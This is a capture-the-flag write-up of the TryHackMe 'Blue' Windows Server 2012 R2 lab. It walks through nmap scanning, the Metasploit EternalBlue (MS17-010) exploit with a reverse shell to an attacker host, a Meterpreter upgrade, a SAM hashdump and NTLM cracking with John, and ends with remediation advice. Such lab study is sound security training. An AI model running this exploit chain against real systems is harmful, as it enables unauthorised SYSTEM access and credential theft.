# TryHackMe — Blue

| | |
|---|---|
| **Platform** | TryHackMe |
| **Difficulty** | Easy |
| **OS** | Windows Server 2012 R2 |
| **Date** | 2026-12-05 |
| **Skills** | `nmap --script vuln`, EternalBlue / MS17-010 (CVE-2017-0143), Metasploit, shell-to-meterpreter upgrade, `hashdump`, NTLM cracking with John |

> Flags and passwords are redacted, following TryHackMe's write-up guidelines.

## Summary

1. The host exposes SMB and a large block of RPC ports. `nmap --script vuln` against port 445 flags it as vulnerable to **MS17-010 (EternalBlue)**, CVE-2017-0143.
2. The Metasploit `ms17_010_eternalblue` module exploits the SMBv1 kernel flaw and lands a shell as **NT AUTHORITY\SYSTEM** directly — no privilege escalation step.
3. EternalBlue is a kernel memory-corruption exploit and is unstable: it took several attempts and intermittent network timeouts before a session held.
4. The raw shell is upgraded to Meterpreter with `post/multi/manage/shell_to_meterpreter`, then `hashdump` dumps the SAM. The non-default user **Jon**'s NTLM hash cracks against rockyou in under a second.

## 1. Reconnaissance

```bash
sudo nmap -p- --min-rate 1000 -T4 -oN ports.txt <TARGET>
```

```
Not shown: 62040 closed tcp ports (reset), 3483 filtered tcp ports (no-response)
PORT      STATE SERVICE
135/tcp   open  msrpc
139/tcp   open  netbios-ssn
445/tcp   open  microsoft-ds
3389/tcp  open  ms-wbt-server
5985/tcp  open  wsman
47001/tcp open  winrm
49153-49199/tcp open  unknown
```

The `retransmission cap hit` warning and the mix of `closed` and `filtered` mean the scan rate was high enough to lose some packets; the scattered `filtered` ports are noise from that, not a firewall.

```bash
sudo nmap -p 135,139,445,3389,5985,47001,49153,49154,49155,49171,49172,49199 -sV -sC -oN serveis.txt <TARGET>
```

```
445/tcp   open  microsoft-ds  Windows Server 2012 R2 Datacenter 9600 microsoft-ds
| smb-security-mode:
|   account_used: guest
|_  message_signing: disabled (dangerous, but default)
| smb-os-discovery:
|   OS: Windows Server 2012 R2 Datacenter 9600
|   Computer name: WIN-JO6REVNMMMP
|_  Workgroup: WORKGROUP
```

**Windows Server 2012 R2**, workgroup, and the attack surface is essentially SMB plus RPC — no web service (5985/47001 are WinRM, not pages).

## 2. Vulnerability scan

When the surface is an old SMB stack, the question is not what is *inside* the shares but whether the SMB *service itself* has a known flaw. nmap's `vuln` script category checks exactly that:

```bash
sudo nmap -p 445 --script vuln -oN vuln.txt <TARGET>
```

```
| smb-vuln-ms17-010:
|   VULNERABLE:
|   Remote Code Execution vulnerability in Microsoft SMBv1 servers (ms17-010)
|     State: VULNERABLE
|     IDs:  CVE:CVE-2017-0143
|     Risk factor: HIGH
|_      https://technet.microsoft.com/.../ms17-010.aspx
```

**MS17-010 / CVE-2017-0143 — EternalBlue.** This is the SMBv1 flaw behind the 2017 WannaCry ransomware. It is a kernel memory-corruption bug: when it lands it yields SYSTEM outright, and when it fails it can bluescreen the target. On a CTF a crash just means a reset; on a real engagement it is an exploit you do not fire casually.

## 3. Exploitation

```
msf6 > use exploit/windows/smb/ms17_010_eternalblue
msf6 exploit(...) > set RHOSTS <TARGET>
msf6 exploit(...) > set LHOST <ATTACKER_IP>
msf6 exploit(...) > set payload windows/x64/shell/reverse_tcp
msf6 exploit(...) > run
```

The plain `windows/x64/shell/reverse_tcp` payload was chosen over the default Meterpreter one — EternalBlue is more reliable with a simple shell, and the Meterpreter can be staged afterwards.

### The instability was the real obstacle

The exploit did not land cleanly. Across attempts it produced, in turn:

```
[*] Exploit completed, but no session was created.
...
[-] Could not make SMBv1 connection. Rex::ConnectionTimeout ... timed out.
...
[-] Exploit failed: Read timeout expired when reading from the Socket (timeout=30)
```

Reading these correctly matters, because each says something different:

- **"completed, but no session"** — the exploit ran but no shell came back. Normal for EternalBlue; retry.
- **`Rex::ConnectionTimeout` on the initial check** — could not even connect. Either the box crashed, or the VPN dropped. A `ping` distinguishes the two: here the host still answered, so it was the network.
- **`Read timeout` after `SMB1 session setup ... success`** — the exploit got most of the way through and then the connection stalled. Again the host was still up on ping, pointing at the THM VPN's latency rather than a crash or the exploit itself.

**Dead end:** on an earlier IP I retried the module several times in quick succession and the machine stopped responding to ping entirely — the repeated kernel-corruption attempts had crashed it, forcing a restart (and a new IP). That is the documented risk of EternalBlue. The lesson: fire it once, wait, and check the host is still alive before firing again, rather than hammering it.

After a restart and a few spaced-out `run` attempts that rode out the latency, a session held:

```
[*] Sending stage ...
C:\Windows\system32> whoami
nt authority\system
```

SYSTEM on the first shell. EternalBlue exploits the kernel, so there is no user stage and no privilege escalation — you arrive as SYSTEM.

**Note to self:** `whoami` returning the current directory name is not the answer — `C:\Windows\system32` is where the shell lands, not the account. `whoami` (or `echo %username%`) gives the user.

## 4. Flags

```
C:\Windows\system32> dir C:\*flag*.txt /s /b
C:\flag1.txt
C:\Users\Jon\Documents\flag3.txt
C:\Windows\System32\config\flag2.txt
```

A single recursive search finds all three. Their locations are deliberate teaching points:

- `C:\flag1.txt` — the root of the drive ("access the machine").
- `C:\Windows\System32\config\flag2.txt` — the `config` directory, where the SAM and SYSTEM registry hives live (the password store).
- `C:\Users\Jon\Documents\flag3.txt` — a user's documents, revealing the non-default user **Jon**.

```
C:\Windows\system32> type C:\flag1.txt
<redacted>
```

(The raw EternalBlue shell is fragile and froze once mid-session; pressing Enter brought the prompt back. If it dies, `sessions -l` shows whether the session itself survived before re-exploiting.)

## 5. Upgrading the shell and dumping hashes

The room walks through converting the raw shell to Meterpreter. Background the shell with **Ctrl+Z**, then:

```
msf6 > use post/multi/manage/shell_to_meterpreter
msf6 post(...) > show options
```

```
   SESSION  -1   yes   The session to run this module on
```

The required option to change is **`SESSION`** — the default `-1` is not a valid session id.

```
msf6 post(...) > sessions -l          # find the raw shell's id (1)
msf6 post(...) > set SESSION 1
msf6 post(...) > set LHOST <ATTACKER_IP>
msf6 post(...) > run
```

The first run completed but silently created no session. A second run succeeded:

```
[*] Meterpreter session 2 opened
```

```
msf6 > sessions -i 2
meterpreter > hashdump
Administrator:500:aad3b435...:<redacted>:::
Guest:501:aad3b435...:31d6cfe0d16ae931b73c59d7e0c089c0:::
Jon:1002:aad3b435...:<redacted>:::
```

`hashdump` reads the SAM — possible only because we are SYSTEM. The format of each line is `user:RID:LMhash:NTLMhash:::`. The LM hash (`aad3b435...`) is the empty-password placeholder; the field after it is the **NTLM** hash, which is what gets cracked. The non-default user is **Jon** (RID 1002; Administrator and Guest are built in).

## 6. Cracking Jon's hash

On Kali, save the NTLM hash to a file and crack it with John:

```bash
echo '<NTLM_hash>' > jon.hash
john --format=nt --wordlist=/usr/share/wordlists/rockyou.txt jon.hash
```

`--format=nt` tells John the hash is NTLM; without it John guesses and often picks wrong.

```
<redacted>         (?)
1g 0:00:00:00 DONE ...
```

Cracked in under a second — the password is in rockyou.

**Note to self:** `echo > file` runs on the Kali terminal, not inside Meterpreter. I first typed it into the Meterpreter prompt by mistake.

## Attack chain

```
nmap -p- → SMB (445) + RPC + WinRM, Windows Server 2012 R2
     → nmap -p445 --script vuln → MS17-010 VULNERABLE (CVE-2017-0143, EternalBlue)
     → msf ms17_010_eternalblue, shell/reverse_tcp payload
     → several failed attempts (crash once, VPN timeouts) → session as NT AUTHORITY\SYSTEM
     → dir C:\*flag*.txt /s /b → three flags (root, config, Jon's documents)
     → Ctrl+Z → post/multi/manage/shell_to_meterpreter (set SESSION) → meterpreter
     → hashdump → Jon's NTLM hash → john --format=nt + rockyou → password
```

## Root causes and remediation

| Issue | Fix |
|---|---|
| SMBv1 enabled | Disable SMBv1 entirely; it has no safe use in 2026 and is the vector for this whole class of attack |
| MS17-010 unpatched | Apply the March 2017 update. It has been available for nine years |
| Windows Server 2012 R2, out of support since October 2023 | Migrate to a supported OS; no patch level fixes an unsupported kernel |
| A user password crackable from rockyou (`<redacted>`) | Enforce length and complexity; an 8-character dictionary-adjacent password falls instantly |
| SMB exposed to untrusted networks | Firewall 445 off the perimeter; never expose SMB directly |
| NTLM hashes recoverable once SYSTEM | Expected once the box is owned, but LSA Protection and Credential Guard raise the bar on a modern OS |

## Lessons learned

- **`nmap --script vuln` is the move when the surface is an old service.** It named the exploit outright.
- **EternalBlue gives SYSTEM with no escalation**, because it corrupts the kernel. There is no user-then-root path.
- **EternalBlue is unstable, and the error messages are not interchangeable.** "No session" means retry; a connection timeout means you could not reach the host; a read timeout mid-exploit means the connection stalled. A `ping` tells you whether the box crashed or the network dropped.
- **Do not hammer a memory-corruption exploit.** Repeated attempts crashed the host and forced a restart. Fire once, wait, verify it is alive.
- **A simpler payload is often more reliable than Meterpreter for EternalBlue**; stage Meterpreter afterwards with `shell_to_meterpreter`.
- **`whoami` returning `C:\Windows\system32` is the directory, not the user.** Run the command, do not read the prompt.
- **`dir C:\*flag*.txt /s /b` searches the whole drive** — the Windows equivalent of `find / -name`.
- **`hashdump` needs SYSTEM**, and the NTLM hash is the field after the `aad3b435...` LM placeholder.
- **`--format=nt` is required for NTLM in John**, and `echo > file` belongs on the Kali terminal, not in Meterpreter.
